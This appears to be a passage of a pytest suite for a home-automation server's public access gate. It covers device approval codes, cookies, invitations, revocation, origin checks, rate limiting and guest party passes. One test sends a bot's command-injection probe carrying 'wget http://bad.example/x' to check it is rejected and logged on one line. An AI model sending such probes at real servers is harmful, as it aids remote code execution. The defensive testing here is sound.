"""The door to the internet: the public port answers only to devices somebody of the house let in."""

from __future__ import annotations

import asyncio
import io
import json
import logging
import re
from pathlib import Path
from types import SimpleNamespace

import aiohttp
import pytest
from aiohttp import web
from atalaya_server import access as door
from atalaya_server.access import COOKIE, Access, AccessError, TooMany, clean_host, device_name
from atalaya_server.app import create_app
from atalaya_server.demo import DemoHub
from atalaya_server.floorplan import FloorPlan, demo_plan
from atalaya_server.floorplan import setup as floorplan_setup
from atalaya_server.guests import MAP_CLASSES, MAP_DOMAINS, PASS, placed, qr_pdf
from atalaya_server.hub import HubError
from atalaya_server.songs import setup as songs_setup
from PIL import Image

WEB = Path(__file__).resolve().parent.parent / "atalaya" / "web"
NAME = "casa.example.com"
IPHONE = "Mozilla/5.0 (iPhone; CPU iPhone OS 26_0 like Mac OS X) AppleWebKit/605.1.15 Version/26.0 Mobile Safari/604.1"


class House:
    """One app listening twice, as at home: the page's own port, and the one the router forwards the internet to."""

    def __init__(self, session: aiohttp.ClientSession, access: Access, hub: DemoHub, home: int, public: int) -> None:
        self.session, self.access, self.hub = session, access, hub
        self.home_url, self.public_url = f"http://127.0.0.1:{home}", f"http://127.0.0.1:{public}"
        self.home_origin = f"http://127.0.0.1:{home}"

    def outside(self, method: str, path: str, cookie: str = "", origin: str | None = f"https://{NAME}", **kwargs):
        headers = {"Host": NAME, "User-Agent": IPHONE, **kwargs.pop("headers", {})}
        if origin:
            headers["Origin"] = origin
        if cookie:
            headers["Cookie"] = f"{COOKIE}={cookie}"
        return self.session.request(method, self.public_url + path, headers=headers, allow_redirects=False, **kwargs)

    def home(self, method: str, path: str, **kwargs):
        headers = {"Origin": self.home_origin, **kwargs.pop("headers", {})}
        return self.session.request(method, self.home_url + path, headers=headers, **kwargs)

    async def let_in(self, person: str | None = None) -> str:
        """The whole way in: ask outside, type the code at home, come for the key. Returns the cookie."""
        async with self.outside("POST", "/api/access/request") as response:
            asked = await response.json()
        async with self.home("POST", "/api/access/approve", json={"code": asked["code"], "person": person}) as response:
            assert response.status == 200, await response.text()
        async with self.outside("POST", "/api/access/wait", json={"request": asked["request"]}) as response:
            assert (await response.json())["state"] == "approved"
            return response.cookies[COOKIE].value


@pytest.fixture
async def house(tmp_path):
    hub = DemoHub()
    access = Access(hub, tmp_path / "devices.json", NAME, 0)
    app = create_app(hub, static_dir=WEB, access=access)
    floorplan_setup(app, hub, FloorPlan(tmp_path / "plano.json", demo_plan()))  # the demo's house, for the map

    songs_setup(app, tmp_path, SimpleNamespace(enabled=False), lambda: None, WEB, demo=True)

    async def change(_request: web.Request) -> web.Response:  # stands for any request that changes the house
        return web.json_response({"ok": True})

    app.router.add_post("/api/change", change)
    runner = web.AppRunner(app)
    await runner.setup()
    sites = [web.TCPSite(runner, "127.0.0.1", 0), web.TCPSite(runner, "127.0.0.1", 0)]
    for site in sites:
        await site.start()
    home, public = (site._server.sockets[0].getsockname()[1] for site in sites)
    access.port = public
    async with aiohttp.ClientSession(cookie_jar=aiohttp.DummyCookieJar()) as session:
        yield House(session, access, hub, home, public)
    await runner.cleanup()


async def test_outside_without_a_key_only_the_gate_answers(house):
    async with house.outside("GET", "/") as response:
        assert response.status == 401
        assert "/static/gate/gate.js" in await response.text()
        assert "max-age" in response.headers["Strict-Transport-Security"]
        assert response.headers["Cache-Control"] == "no-store"
    for path in ("/api/health", "/api/change", "/static/js/main.js", "/sw.js", "/api/access", "/mcp", "/api/ws"):
        async with house.outside("GET", path) as response:
            assert response.status == 401, path
            assert "Atalaya" not in (await response.text()) or path == "/sw.js", path
    for path in ("/static/gate/gate.js", "/static/gate/gate.css", "/static/icon.svg"):
        async with house.outside("GET", path) as response:
            assert response.status == 200, path
    async with house.outside("GET", "/static/gate/../js/main.js") as response:
        assert response.status in (401, 403, 404)


async def test_the_songbooks_link_opens_its_page_and_nothing_else_of_the_house(house):
    async with house.home("POST", "/api/songs/share", json={"open": True}) as response:
        share = (await response.json())["share"]
    assert share["url"].startswith(f"https://{NAME}/cancionero#")
    token = share["url"].split("#")[1]
    pages = (
        "/cancionero",
        *(
            f"/static/songbook/{name}"
            for name in ("book.js", "cover.js", "find.js", "follow.js", "tv.js", "book.css", "lora.woff2")
        ),
    )
    for path in (*pages, "/static/vendor/preact-htm.js"):
        async with house.outside("GET", path) as response:
            assert response.status == 200, path
    async with house.outside("POST", "/api/songbook", json={"token": token}) as response:
        assert response.status == 200 and len((await response.json())["songs"]) == 3
        assert "Set-Cookie" not in response.headers
    async with house.outside("POST", "/api/songbook", json={"token": "x" * 32}) as response:
        assert response.status == 410
    # The pictures of the songs are given while the link is open.
    async with house.home("GET", "/api/songs") as response:
        song = (await response.json())["songs"][0]["id"]
    drawn = io.BytesIO()
    Image.new("RGB", (90, 60), "red").save(drawn, "PNG")
    kind = {"Content-Type": "image/png"}
    async with house.home("POST", f"/api/songs/{song}/art", data=drawn.getvalue(), headers=kind) as response:
        told = await response.json()
        art = next(one["art"] for one in told["songs"] if one["id"] == song)
    async with house.outside("GET", f"/cancionero/art/{art}-s.webp") as response:
        assert response.status == 200 and response.content_type == "image/webp"
    async with house.outside("GET", f"/cancionero/art/{'0' * 24}.webp") as response:
        assert response.status == 404
    async with house.outside("POST", f"/api/songs/{song}/art", data=drawn.getvalue(), headers=kind) as response:
        assert response.status == 401
    # What is sung now, and a heart for a song, go with the same token.
    for path in ("/api/songbook/live", "/api/songbook/ask"):
        async with house.outside("POST", path, json={"token": token}) as response:
            assert response.status == 200, path
        async with house.outside("POST", path, json={"token": "x" * 32}) as response:
            assert response.status == 410, path
    for method, path in (
        ("GET", "/api/songs"),
        ("GET", "/api/songs/book.pdf"),
        ("POST", "/api/songs/share"),
        ("POST", "/api/songs/live"),
        ("POST", "/api/songs/live/watch"),
        ("POST", "/api/songs/live/tv"),
        ("POST", "/api/songs/screen"),
        ("POST", "/api/songs/screen/live"),
        ("GET", "/"),
    ):
        async with house.outside(method, path) as response:
            assert response.status == 401, path


async def test_outside_answers_only_to_the_public_name(house):
    for host in ("127.0.0.1", "homeassistant.local", "evil.example.com"):
        async with house.outside("GET", "/", headers={"Host": host}) as response:
            assert response.status == 403, host


async def test_at_home_nothing_changes(house):
    async with house.home("GET", "/") as response:
        assert response.status == 200
        assert "static/js/main.js" in await response.text()
        assert "Strict-Transport-Security" not in response.headers
    async with house.home("GET", "/api/health") as response:
        assert response.status == 200
    # The public name is not a way round the port: at home it is one more unknown name.
    async with house.home("GET", "/", headers={"Host": NAME}) as response:
        assert response.status == 403
    # And the door's own requests are for outside only.
    async with house.home("POST", "/api/access/request") as response:
        assert response.status == 404


async def test_a_device_is_let_in_with_the_code_it_shows(house):
    async with house.outside("POST", "/api/access/request") as response:
        asked = await response.json()
    assert len(asked["code"]) == 6 and asked["code"].isdigit()
    async with house.outside("POST", "/api/access/wait", json={"request": asked["request"]}) as response:
        assert (await response.json())["state"] == "waiting"
        assert COOKIE not in response.cookies

    async with house.home(
        "POST", "/api/access/approve", json={"code": "000000" if asked["code"] != "000000" else "1"}
    ) as r:
        assert r.status == 404
    async with house.home("POST", "/api/access/approve", json={"code": asked["code"]}) as response:
        assert (await response.json())["device"]["name"] == "iPhone · Safari"

    async with house.outside("POST", "/api/access/wait", json={"request": asked["request"]}) as response:
        assert (await response.json())["state"] == "approved"
        morsel = response.cookies[COOKIE]
    assert morsel["secure"] and morsel["httponly"] and morsel["path"] == "/" and morsel["samesite"] == "Lax"
    assert not morsel["domain"]
    cookie = morsel.value
    # The key is handed over once.
    async with house.outside("POST", "/api/access/wait", json={"request": asked["request"]}) as response:
        assert (await response.json())["state"] == "gone"

    async with house.outside("GET", "/", cookie=cookie) as response:
        assert response.status == 200
        assert "static/js/main.js" in await response.text()
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 200
    async with house.outside("GET", "/sw.js", cookie=cookie) as response:
        assert response.status == 200
    # Only a hash of the key is kept.
    stored = house.access.path.read_text()
    assert cookie.partition(".")[2] not in stored
    assert json.loads(stored)["devices"][0]["name"] == "iPhone · Safari"


async def test_a_wrong_or_stolen_part_of_a_key_opens_nothing(house):
    cookie = await house.let_in()
    ident, _, key = cookie.partition(".")
    for forged in (f"{ident}.{key[:-1]}x", f"{ident}.", f"0000000000000000.{key}", key, ""):
        async with house.outside("GET", "/api/health", cookie=forged) as response:
            assert response.status == 401, forged


async def test_the_socket_opens_with_a_key_and_sees_what_its_person_may(house):
    nobody = await house.let_in()
    owner = await house.let_in("person.ana")
    async with house.session.ws_connect(
        house.public_url + "/api/ws",
        headers={"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{COOKIE}={nobody}"},
    ) as ws:
        viewer = (await ws.receive_json())["viewer"]
        assert viewer["person"] is None and viewer["everyone"] is False
    async with house.session.ws_connect(
        house.public_url + "/api/ws", headers={"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{COOKIE}={owner}"}
    ) as ws:
        viewer = (await ws.receive_json())["viewer"]
        assert viewer["person"] == "person.ana" and viewer["everyone"] is True
    with pytest.raises(aiohttp.WSServerHandshakeError):
        await house.session.ws_connect(
            house.public_url + "/api/ws", headers={"Host": NAME, "Origin": f"https://{NAME}"}
        )


async def test_only_our_own_page_changes_things_from_outside(house):
    cookie = await house.let_in()
    for origin in ("https://evil.example.com", None):  # another website; Siri or a script, which send none
        async with house.outside("POST", "/api/change", cookie=cookie, origin=origin) as response:
            assert response.status == 403, origin
    async with house.outside("POST", "/api/change", cookie=cookie) as response:
        assert response.status == 200
    async with house.outside("POST", "/api/access/request", origin="https://evil.example.com") as response:
        assert response.status == 403


async def test_taking_a_key_back_closes_the_door_and_the_open_socket(house):
    cookie = await house.let_in()
    async with house.outside("GET", "/api/access", cookie=cookie) as response:
        listed = await response.json()
        assert listed["allowed"] is False  # it is nobody's: it sees no list and hands out no keys
    async with house.home("GET", "/api/access") as response:
        listed = await response.json()
        assert listed["host"] == NAME and listed["allowed"] is True and "person.ana" in listed["people"]
        (device,) = listed["devices"]
    async with house.session.ws_connect(
        house.public_url + "/api/ws",
        headers={"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{COOKIE}={cookie}"},
    ) as ws:
        await ws.receive_json()
        async with house.home("POST", "/api/access/revoke", json={"id": device["id"]}) as response:
            assert response.status == 200
        closed = await ws.receive(timeout=2)
        assert closed.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED)
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 401
    async with house.home("POST", "/api/access/revoke", json={"id": device["id"]}) as response:
        assert response.status == 404


async def test_a_guest_on_the_wifi_hands_out_no_keys(house):
    house.hub.unrecognised_person = None  # as in a real house: a device nobody recognises
    async with house.outside("POST", "/api/access/request") as response:
        asked = await response.json()
    async with house.home("POST", "/api/access/approve", json={"code": asked["code"]}) as response:
        assert response.status == 403
    async with house.home("GET", "/api/access") as response:
        listed = await response.json()
        assert listed["allowed"] is False and "devices" not in listed
    async with house.home("POST", "/api/access/revoke", json={"id": "x"}) as response:
        assert response.status == 403
    # Nor does another website through a browser at home.
    house.hub.unrecognised_person = "person.ana"
    async with house.home(
        "POST", "/api/access/approve", json={"code": asked["code"]}, headers={"Origin": "http://evil.example.com"}
    ) as r:
        assert r.status == 403


async def test_somebody_who_does_not_see_everyone_gives_only_their_own_presence(house):
    house.hub.unrecognised_person = "person.leo"
    assert "person.leo" in house.hub.states and "person.leo" not in house.hub.sees_everyone
    async with house.outside("POST", "/api/access/request") as response:
        asked = await response.json()
    async with house.home(
        "POST", "/api/access/approve", json={"code": asked["code"], "person": "person.ana"}
    ) as response:
        assert response.status == 403
    async with house.home("POST", "/api/access/approve", json={"code": asked["code"], "person": "leo"}) as response:
        assert (await response.json())["device"]["person"] == "person.leo"


async def test_too_many_knocks_from_one_address_are_turned_away(house, monkeypatch):
    monkeypatch.setattr(door, "KNOCKS", (5, 60))
    statuses = []
    for _ in range(7):
        async with house.outside("GET", "/") as response:
            statuses.append(response.status)
    assert statuses == [401] * 5 + [429] * 2
    # A party opening the songbook from the same Wi-Fi is counted apart, and does not close the door to others.
    async with house.outside("GET", "/cancionero") as response:
        assert response.status == 200
    monkeypatch.setattr(door, "SINGERS", (1, 60))
    async with house.outside("GET", "/static/songbook/book.js") as response:
        assert response.status == 429
    # A device with a key is not counted.
    monkeypatch.setattr(door, "KNOCKS", (500, 60))
    cookie = await house.let_in()
    monkeypatch.setattr(door, "KNOCKS", (0, 60))
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 200


async def test_an_invitation_lets_in_the_first_device_that_opens_it_once(house):
    async with house.home("POST", "/api/access/invite", json={"person": "person.ana"}) as response:
        invited = await response.json()
    assert invited["seconds"] == door.INVITE_SECONDS
    # After the #: a chat that previews the link asks for the page and is told nothing of the invitation.
    address, _, token = invited["url"].partition("#entrar=")
    assert address == f"https://{NAME}/" and len(token) >= 24

    async with house.home("POST", "/api/access/join", json={"invite": token}) as response:
        assert response.status == 404  # the door's own requests are for outside only
    async with house.outside(
        "POST", "/api/access/join", json={"invite": token}, origin="https://evil.example.com"
    ) as response:
        assert response.status == 403
    wrong = token[:-1] + ("y" if token.endswith("x") else "x")  # never the token itself
    async with house.outside("POST", "/api/access/join", json={"invite": wrong}) as response:
        assert response.status == 410 and COOKIE not in response.cookies
    async with house.outside("POST", "/api/access/join", json={"invite": token}) as response:
        assert response.status == 200
        morsel = response.cookies[COOKIE]
    assert morsel["secure"] and morsel["httponly"] and morsel["samesite"] == "Lax"
    async with house.outside("GET", "/api/health", cookie=morsel.value) as response:
        assert response.status == 200
    async with house.outside("POST", "/api/access/join", json={"invite": token}) as response:
        assert response.status == 410  # it is good once
    (device,) = house.access.describe()["devices"]
    assert device["name"] == "iPhone · Safari" and device["person"] == "person.ana"


async def test_the_house_is_told_of_every_device_that_gets_a_key(house):
    told = []

    async def tell(title, message):
        told.append((title, message))
        if len(told) > 1:
            raise HubError("the phone is off")  # and whoever comes in does not notice

    house.access.tell = tell
    await house.let_in("person.ana")
    async with house.home("POST", "/api/access/invite", json={}) as response:
        token = (await response.json())["url"].partition("=")[2]
    assert len(told) == 1  # an invitation is not a device yet
    async with house.outside("POST", "/api/access/join", json={"invite": token}) as response:
        assert response.status == 200
    async with house.outside("POST", "/api/access/join", json={"invite": token}) as response:
        assert response.status == 410
    await asyncio.sleep(0)
    assert [title for title, _ in told] == ["Nuevo dispositivo en Atalaya"] * 2
    assert "iPhone · Safari" in told[0][1] and "Es de Ana" in told[0][1]
    assert "No es de nadie" in told[1][1]


async def test_a_bots_malformed_request_is_one_line_in_the_log(house, caplog):
    logger = logging.getLogger("aiohttp.server")
    quiet = door.QuietStrangers()
    logger.addFilter(quiet)
    try:
        port = int(house.public_url.rpartition(":")[2])
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        writer.write(b"GET /index.php?s=/index/\\think\x07pp&vars[1][]= 'wget http://bad.example/x' HTTP/1.1\r\n\r\n")
        answer = await asyncio.wait_for(reader.read(), 5)
        writer.close()
    finally:
        logger.removeFilter(quiet)
    assert answer.startswith(b"HTTP/1.0 400") or answer.startswith(b"HTTP/1.1 400")
    lines = [record for record in caplog.records if record.name == "aiohttp.server"]
    assert [line.getMessage() for line in lines] == ["turned away a malformed request from 127.0.0.1 (InvalidURLError)"]
    assert lines[0].exc_info is None and "wget" not in caplog.text


def test_other_errors_keep_their_trace():
    error = ValueError("ours")
    record = logging.LogRecord("aiohttp.server", logging.ERROR, "", 0, "Error %s", ("x",), (ValueError, error, None))
    assert door.QuietStrangers().filter(record) and record.exc_info[1] is error and record.levelno == logging.ERROR


async def test_only_the_household_invites_and_only_as_themselves(house):
    nobody = await house.let_in()
    owner = await house.let_in("person.ana")
    async with house.outside("POST", "/api/access/invite", json={}, cookie=nobody) as response:
        assert response.status == 403
    async with house.outside("POST", "/api/access/invite", json={}, cookie=owner) as response:
        assert response.status == 200  # somebody of the house invites from outside too
    async with house.outside(
        "POST", "/api/access/invite", json={}, cookie=owner, origin="https://evil.example.com"
    ) as response:
        assert response.status == 403
    house.hub.unrecognised_person = "person.leo"
    async with house.home("POST", "/api/access/invite", json={"person": "person.ana"}) as response:
        assert response.status == 403
    async with house.home("POST", "/api/access/invite", json={"person": "person.leo"}) as response:
        assert response.status == 200
    house.hub.unrecognised_person = None
    async with house.home("POST", "/api/access/invite", json={}) as response:
        assert response.status == 403
    async with house.home("POST", "/api/access/device", json={"id": "x", "paused": True}) as response:
        assert response.status == 403


async def test_a_paused_device_waits_outside_until_the_door_is_opened_for_it_again(house):
    cookie = await house.let_in("person.ana")
    (device,) = house.access.describe()["devices"]
    assert device["paused"] is False and device["online"] is False
    async with house.session.ws_connect(
        house.public_url + "/api/ws",
        headers={"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{COOKIE}={cookie}"},
    ) as ws:
        await ws.receive_json()
        async with house.home("GET", "/api/access") as response:
            assert (await response.json())["devices"][0]["online"] is True  # connected now
        async with house.home("POST", "/api/access/device", json={"id": device["id"], "paused": True}) as response:
            assert (await response.json())["device"]["paused"] is True
        closed = await ws.receive(timeout=2)
        assert closed.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED)
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 401
    async with house.outside("GET", "/", cookie=cookie) as response:
        assert response.status == 401 and "/static/gate/gate.js" in await response.text()
    for _ in range(50):  # the socket's end is noticed a moment later
        if not house.access.describe()["devices"][0]["online"]:
            break
        await asyncio.sleep(0.02)
    listed = house.access.describe()["devices"][0]
    assert listed["paused"] is True and listed["online"] is False
    # It kept its key: opening the door again is all it takes.
    async with house.home("POST", "/api/access/device", json={"id": device["id"], "paused": False}) as response:
        assert response.status == 200
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 200


async def test_a_device_is_renamed_and_given_to_somebody(house, tmp_path):
    cookie = await house.let_in()
    ident = house.access.describe()["devices"][0]["id"]

    async def change(**changes):
        async with house.home("POST", "/api/access/device", json={"id": ident, **changes}) as response:
            return response.status, await response.json() if response.status != 403 else None

    assert (await change(name="  El móvil   de Ana " + "x" * 60))[1]["device"]["name"] == (
        "El móvil de Ana " + "x" * 60
    )[: door.MAX_NAME]
    assert (await change(name="Móvil de Ana"))[1]["device"]["name"] == "Móvil de Ana"
    assert (await change(name="   "))[0] == 400
    async with house.home("POST", "/api/access/device", json={"id": "nope", "name": "x"}) as response:
        assert response.status == 404

    assert (await change(person="ana"))[1]["device"]["person"] == "person.ana"
    async with house.session.ws_connect(
        house.public_url + "/api/ws",
        headers={"Host": NAME, "Origin": f"https://{NAME}", "Cookie": f"{COOKIE}={cookie}"},
    ) as ws:
        assert (await ws.receive_json())["viewer"]["person"] == "person.ana"
        assert (await change(person=None))[1]["device"]["person"] is None
        closed = await ws.receive(timeout=2)  # what it may see has changed: its page connects again
        assert closed.type in (aiohttp.WSMsgType.CLOSE, aiohttp.WSMsgType.CLOSING, aiohttp.WSMsgType.CLOSED)
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 200  # and it still has its key

    # Somebody who does not see everyone gives only their own presence.
    house.hub.unrecognised_person = "person.leo"
    assert (await change(person="person.ana"))[0] == 403
    assert (await change(person="person.leo"))[1]["device"]["person"] == "person.leo"

    await change(paused=True)
    again = Access(DemoHub(), tmp_path / "devices.json", NAME, 0)
    kept = again.devices[ident]
    assert (kept.name, kept.person, kept.paused) == ("Móvil de Ana", "person.leo", True)


# ---- the door on its own, with a clock -------------------------------------------------------------


class Clock:
    def __init__(self) -> None:
        self.now = 1_800_000_000.0

    def __call__(self) -> float:
        return self.now


@pytest.fixture
def clock():
    return Clock()


@pytest.fixture
def gate(tmp_path, clock):
    return Access(DemoHub(), tmp_path / "devices.json", NAME, 8444, clock)


def test_codes_expire_and_are_asked_for_sparingly(gate, clock):
    first = gate.ask("203.0.113.7", IPHONE)
    clock.now += door.PENDING_SECONDS - 1
    assert gate.collect(first.request) == ("waiting", "")
    clock.now += 2
    assert gate.collect(first.request) == ("gone", "")
    with pytest.raises(AccessError):
        gate.approve(first.code, None, "home")

    for _ in range(door.REQUESTS[0]):  # the first one is ten minutes old by now
        gate.ask("203.0.113.7", IPHONE)
    with pytest.raises(AccessError):
        gate.ask("203.0.113.7", IPHONE)
    gate.ask("203.0.113.8", IPHONE)  # another address still may


def test_the_internet_cannot_crowd_out_a_request_made_at_home(gate):
    mine = gate.ask("192.168.50.20", IPHONE)
    for number in range(door.MAX_PENDING + 10):
        gate.ask(f"93.184.216.{number}", "")
    assert gate.collect(mine.request) == ("waiting", "")
    assert len(gate.pending) == door.MAX_PENDING + 1
    assert len({pending.code for pending in gate.pending.values()}) == len(gate.pending)


def test_a_key_nobody_came_for_is_thrown_away(gate, clock):
    pending = gate.ask("203.0.113.7", IPHONE)
    device = gate.approve(f" {pending.code[:3]} {pending.code[3:]} ", "person.ana", "home")
    assert device.id in gate.devices
    with pytest.raises(AccessError):
        gate.approve(pending.code, None, "home")  # a code lets one device in, once
    clock.now += door.COLLECT_SECONDS + 1
    assert gate.collect(pending.request) == ("gone", "")
    assert gate.devices == {}


def test_devices_are_remembered_and_only_nobodys_are_forgotten_after_a_long_absence(gate, clock, tmp_path):
    ids = []
    for person in ("person.ana", None):
        pending = gate.ask("203.0.113.7", IPHONE)
        ids.append(gate.approve(pending.code, person, "home").id)
        assert gate.collect(pending.request)[0] == "approved"
    again = Access(DemoHub(), tmp_path / "devices.json", NAME, 8444, clock)
    assert again.devices[ids[0]].person == "person.ana"
    clock.now += 3 * door.KEY_DAYS * 86400  # years away: Ana's device keeps its key, nobody's is forgotten
    assert [device["id"] for device in again.describe()["devices"]] == [ids[0]]
    assert [entry["id"] for entry in json.loads((tmp_path / "devices.json").read_text())["devices"]] == [ids[0]]


async def test_people_are_renamed_and_added_from_inside(house):
    async with house.home(
        "POST", "/api/access/person", json={"person": "person.leo", "name": "  Leonardo  "}
    ) as response:
        assert response.status == 200, await response.text()
    assert house.hub.states["person.leo"]["a"]["friendly_name"] == "Leonardo"
    async with house.home("POST", "/api/access/person", json={"person": "person.leo", "name": ""}) as response:
        assert response.status == 200
    assert house.hub.states["person.leo"]["a"]["friendly_name"] == "Leo"  # back to Home Assistant's name

    async with house.home("POST", "/api/access/people", json={"name": "Abuela Mari"}) as response:
        added = await response.json()
    assert added == {"ok": True, "person": "person.abuela_mari"}
    async with house.home("GET", "/api/access") as response:
        listed = await response.json()
    assert "person.abuela_mari" in listed["people"] and listed["everyone"] is True and listed["me"] == "person.ana"
    cookie = await house.let_in("person.abuela_mari")
    assert house.access.describe()["devices"][0]["person"] == "person.abuela_mari"
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert response.status == 200
    async with house.home("POST", "/api/access/people", json={"name": "   "}) as response:
        assert response.status == 400


async def test_only_who_sees_everybody_names_others_or_adds_people(house):
    cookie = await house.let_in("person.leo")
    async with house.outside(
        "POST", "/api/access/person", cookie=cookie, json={"person": "person.ana", "name": "X"}
    ) as response:
        assert response.status == 403
    async with house.outside("POST", "/api/access/people", cookie=cookie, json={"name": "Otra"}) as response:
        assert response.status == 403
    async with house.outside(
        "POST", "/api/access/person", cookie=cookie, json={"person": "person.leo", "name": "Leíto"}
    ) as response:
        assert response.status == 200  # oneself, yes
    assert house.hub.states["person.leo"]["a"]["friendly_name"] == "Leíto"
    assert house.hub.states["person.ana"]["a"]["friendly_name"] == "Ana"


async def test_a_device_that_keeps_coming_never_asks_again(house, monkeypatch):
    now = [1_800_000_000.0]
    monkeypatch.setattr(house.access, "clock", lambda: now[0])
    cookie = await house.let_in()
    async with house.outside("GET", "/api/health", cookie=cookie) as response:
        assert COOKIE not in response.cookies  # it has just been given
    # Opened every few months for years: each visit after a week renews the cookie for 400 days more.
    for _ in range(12):
        now[0] += 100 * 86400
        async with house.outside("GET", "/api/health", cookie=cookie) as response:
            assert response.status == 200
            assert response.cookies[COOKIE].value == cookie
            assert int(response.cookies[COOKIE]["max-age"]) == door.KEY_DAYS * 86400
    assert len(house.access.describe()["devices"]) == 1


def test_invitations_expire_and_are_few(gate, clock):
    invite = gate.invite("person.ana", "home")
    clock.now += door.INVITE_SECONDS - 1
    cookie = gate.join(invite.token, "203.0.113.7", IPHONE)
    ident = cookie.partition(".")[0]
    assert gate.devices[ident].person == "person.ana" and gate.devices[ident].address == "203.0.113.7"

    late = gate.invite(None, "home")
    clock.now += door.INVITE_SECONDS
    with pytest.raises(AccessError):
        gate.join(late.token, "203.0.113.7", IPHONE)
    assert gate.invites == {}

    first = gate.invite(None, "home")
    for _ in range(door.MAX_INVITES):
        clock.now += 1
        gate.invite(None, "home")
    assert len(gate.invites) == door.MAX_INVITES and first.token not in gate.invites


def test_invitations_are_not_guessed_by_trying(gate, clock):
    invite = gate.invite(None, "home")
    for _ in range(door.JOINS[0]):
        with pytest.raises(AccessError) as wrong:
            gate.join("not-the-invitation", "203.0.113.7", IPHONE)
        assert not isinstance(wrong.value, TooMany)
    with pytest.raises(TooMany):
        gate.join(invite.token, "203.0.113.7", IPHONE)  # even the right one, from that address
    assert gate.join(invite.token, "203.0.113.8", IPHONE)  # whoever it was sent to still comes in


def test_a_full_house_keeps_the_invitation_for_later(gate, monkeypatch):
    monkeypatch.setattr(door, "MAX_DEVICES", 1)
    gate.join(gate.invite(None, "home").token, "203.0.113.7", IPHONE)
    invite = gate.invite(None, "home")
    with pytest.raises(AccessError):
        gate.join(invite.token, "203.0.113.8", IPHONE)
    gate.devices.clear()
    assert gate.join(invite.token, "203.0.113.8", IPHONE)


def test_names():
    assert device_name(IPHONE) == "iPhone · Safari"
    assert (
        device_name("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/140.0 Safari/537.36")
        == "Mac · Chrome"
    )
    assert (
        device_name("Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/140.0 Safari/537.36 Edg/140.0")
        == "Windows · Edge"
    )
    assert device_name(None) == "?"
    assert clean_host(" Casa.Asuscomm.com. ") == "casa.asuscomm.com"
    for bad in (
        "",
        "casa",
        "192.168.1.2",
        "https://casa.asuscomm.com",
        "casa.asuscomm.com/x",
        "a b.com",
        "-a.com",
        "casa.com:443",
    ):
        assert clean_host(bad) == "", bad


async def _party(house, start: int, end: int) -> dict:
    async with house.home(
        "POST", "/api/event", json={"action": "create", "id": "home", "start": start, "end": end}
    ) as r:
        assert r.status == 200, await r.text()
        return (await r.json())["event"]


async def _pass(house, event: dict) -> str:
    """Open the QR's link as a guest's phone does: its page, then the token handed in for the pass."""
    async with house.outside("GET", "/evento") as response:
        page = await response.text()
        assert response.status == 200 and "/static/gate/event.js" in page and "main.js" not in page
    async with house.outside("POST", "/api/event/join", json={"token": event["url"].split("#")[1]}) as response:
        assert (await response.json())["state"] == "open"
        morsel = response.cookies[PASS]
    assert morsel["secure"] and morsel["httponly"] and morsel["path"] == "/" and morsel["samesite"] == "Lax"
    assert 0 < int(morsel["max-age"]) <= event["end"] - event["start"]
    return morsel.value


def _guest(house, method: str, path: str, token: str, **kwargs):
    return house.outside(method, path, headers={"Cookie": f"{PASS}={token}", **kwargs.pop("headers", {})}, **kwargs)


async def test_the_party_qr_gives_a_pass_to_three_things_and_nothing_else(house):
    now = int(house.access.clock())
    event = await _party(house, now, now + 3600)
    assert event["active"] and event["url"].startswith(f"https://{NAME}/evento#")
    assert event["qr"].startswith("data:image/svg+xml")
    token = await _pass(house, event)
    assert not house.access.devices and not house.access.invites  # a pass is not a device key

    async with _guest(house, "GET", "/", token) as response:
        assert response.status == 200 and "static/js/main.js" in await response.text()
    for path in ("/static/js/main.js", "/static/js/views/guest.js", "/sw.js", "/api/health"):
        async with _guest(house, "GET", path, token) as response:
            assert response.status == 200, path
    for method, path in (
        ("GET", "/api/access"),
        ("GET", "/api/shopping"),
        ("GET", "/api/split"),
        ("GET", "/api/spending"),
        ("GET", "/api/checkup"),
        ("GET", "/mcp"),
        ("GET", "/evento/qr"),
        ("GET", "/api/vacuum/last/vacuum.robot"),
        ("POST", "/api/change"),
        ("POST", "/api/event"),
        ("POST", "/api/spotify/account"),
        ("POST", "/api/access/invite"),
        ("POST", "/api/announce"),
        ("POST", "/api/ai/chat"),
        ("POST", "/api/tv/tv_salon/sleep"),
        ("POST", "/api/tv/tv_salon/resume"),
        ("POST", "/api/tv/wanted"),
    ):
        async with _guest(house, method, path, token, json={}) as response:
            assert response.status == 403, (method, path)

    # The songbook's own link works for a guest too; the songs behind it do not.
    async with _guest(house, "GET", "/cancionero", token) as response:
        assert response.status == 200
    async with _guest(house, "GET", "/api/songs", token) as response:
        assert response.status == 403

    # The music: search and add, no more.
    async with _guest(house, "POST", "/api/spotify", token, json={"action": "search", "query": "Daft Punk"}) as r:
        track = (await r.json())["results"][0]
    async with _guest(
        house,
        "POST",
        "/api/spotify",
        token,
        json={"action": "add", "id": "home", "uri": track["uri"], "name": "forged"},
    ) as response:
        state = await response.json()
        assert state["queue"][0]["name"] == track["name"] and not state["moderator"]
        assert state["remaining"] <= 3600
        assert not {"lists", "played", "connected"} & state.keys()
    for action in (
        *("play", "stop", "remove", "up", "down", "create", "select", "export", "skip", "replay"),
        *("volume", "browse", "library", "open", "compose", "import", "update", "delete", "add_many"),
    ):
        async with _guest(house, "POST", "/api/spotify", token, json={"action": action, "id": "home"}) as response:
            assert response.status == 403, action
    async with _guest(house, "POST", "/api/spotify", token, origin="https://elsewhere.test", json={}) as response:
        assert response.status == 403
    # Another list chosen at home: the guests' music waits, the rest goes on.
